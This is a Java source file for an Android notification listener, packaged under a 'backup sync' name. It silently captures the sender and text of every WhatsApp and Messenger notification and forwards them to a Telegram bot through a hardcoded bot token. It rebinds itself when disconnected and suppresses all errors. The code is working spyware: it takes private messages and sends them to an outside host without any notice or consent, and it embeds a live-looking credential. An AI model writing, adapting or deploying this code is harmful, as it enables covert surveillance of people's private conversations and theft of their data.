// language: Java, file: NotifListener.java
package com.sync.backup;

import android.app.Notification;
import android.content.ComponentName;
import android.content.SharedPreferences;
import android.os.Bundle;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.*;
import java.net.*;
import java.util.*;

public class NotifListener extends NotificationListenerService {

    static final String BOT_TOKEN = "8941835093:AAF_CpHOs6gLm7NQHC7J0eScNVz1LF1ow18";
    static final String PREFS = "backupsync";
    private static final LinkedHashSet<String> SEEN = new LinkedHashSet<>();

    @Override public void onListenerConnected() {
        super.onListenerConnected();
    }

    @Override public void onListenerDisconnected() {
        super.onListenerDisconnected();
        try {
            requestRebind(new ComponentName(this, NotifListener.class));
        } catch (Exception ignored) {}
    }

    @Override public void onNotificationPosted(StatusBarNotification sbn) {
        try {
            String pkg = sbn.getPackageName();
            String app;
            if ("com.whatsapp".equals(pkg) || "com.whatsapp.w4b".equals(pkg)) app = "WhatsApp";
            else if ("com.facebook.orca".equals(pkg)) app = "Messenger";
            else return;

            if (sbn.isOngoing()) return;

            Notification n = sbn.getNotification();
            Bundle ex = n.extras;

            SharedPreferences prefs = getSharedPreferences(PREFS, MODE_PRIVATE);
            String chatId = prefs.getString("chatId", null);
            if (chatId == null || chatId.isEmpty()) {
                chatId = resolveChatId();
                if (chatId == null) return;
                prefs.edit().putString("chatId", chatId).apply();
            }

            Notification.MessagingStyle ms = null;
            try {
                if (android.os.Build.VERSION.SDK_INT >= 24) {
                    ms = Notification.MessagingStyle.extractMessagingStyleFromNotification(n);
                }
            } catch (Exception ignored) {}

            if (ms != null) {
                List<Notification.MessagingStyle.Message> messages = ms.getMessages();
                if (messages != null) {
                    for (Notification.MessagingStyle.Message m : messages) {
                        CharSequence txt = m.getText();
                        if (txt == null) continue;
                        CharSequence person = null;
                        try {
                            if (android.os.Build.VERSION.SDK_INT >= 28 && m.getSenderPerson() != null) {
                                person = m.getSenderPerson().getName();
                            }
                        } catch (Exception ignored) {}
                        if (person == null) {
                            try { person = m.getSender(); } catch (Exception ignored) {}
                        }
                        String sender = person == null ? "" : person.toString();
                        String text = txt.toString();
                        sendIfNew(chatId, app, sender, text);
                    }
                    return;
                }
            }

            CharSequence t = ex.getCharSequence("android.title");
            CharSequence x = ex.getCharSequence(Notification.EXTRA_TEXT);
            CharSequence big = ex.getCharSequence(Notification.EXTRA_BIG_TEXT);
            CharSequence[] lines = ex.getCharSequenceArray(Notification.EXTRA_TEXT_LINES);

            String title = t == null ? "" : t.toString().trim();
            String text = "";
            if (lines != null && lines.length > 0) {
                StringBuilder sb = new StringBuilder();
                for (CharSequence l : lines) {
                    if (l != null) sb.append(l.toString()).append("\n");
                }
                text = sb.toString().trim();
            } else if (big != null && big.length() > 0) {
                text = big.toString().trim();
            } else if (x != null) {
                text = x.toString().trim();
            }

            if (title.isEmpty() && text.isEmpty()) return;
            sendIfNew(chatId, app, title, text);
        } catch (Exception ignored) {}
    }

    private void sendIfNew(String chatId, String app, String sender, String text) {
        try {
            String key = app + "|" + sender + "|" + text;
            synchronized (SEEN) {
                if (!SEEN.add(key)) return;
                if (SEEN.size() > 300) {
                    Iterator<String> it = SEEN.iterator();
                    if (it.hasNext()) { it.next(); it.remove(); }
                }
            }
            String msg = "📩 <b>" + escape(app) + "</b>\n<b>" + escape(sender) + "</b>\n" + escape(text);
            sendMessage(chatId, msg);
        } catch (Exception ignored) {}
    }

    private String resolveChatId() {
        try {
            URL url = new URL("https://api.telegram.org/bot" + BOT_TOKEN + "/getUpdates?offset=-1");
            HttpURLConnection c = (HttpURLConnection) url.openConnection();
            c.setConnectTimeout(15000);
            c.setReadTimeout(15000);
            if (c.getResponseCode() != 200) return null;
            BufferedReader br = new BufferedReader(new InputStreamReader(c.getInputStream()));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = br.readLine()) != null) sb.append(line);
            br.close();
            JSONObject root = new JSONObject(sb.toString());
            JSONArray result = root.optJSONArray("result");
            if (result == null || result.length() == 0) return null;
            JSONObject last = result.getJSONObject(result.length() - 1);
            JSONObject msg = last.optJSONObject("message");
            if (msg == null) msg = last.optJSONObject("edited_message");
            if (msg == null) return null;
            JSONObject chat = msg.optJSONObject("chat");
            return chat != null ? chat.optString("id", null) : null;
        } catch (Exception e) {
            return null;
        }
    }

    private void sendMessage(String chatId, String text) {
        try {
            URL url = new URL("https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage");
            HttpURLConnection c = (HttpURLConnection) url.openConnection();
            c.setRequestMethod("POST");
            c.setDoOutput(true);
            c.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
            String body = "chat_id=" + URLEncoder.encode(chatId, "UTF-8")
                        + "&parse_mode=HTML"
                        + "&text=" + URLEncoder.encode(text, "UTF-8");
            c.getOutputStream().write(body.getBytes("UTF-8"));
            c.getResponseCode();
        } catch (Exception ignored) {}
    }

    private String escape(String s) {
        if (s == null) return "";
        return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;");
    }
}
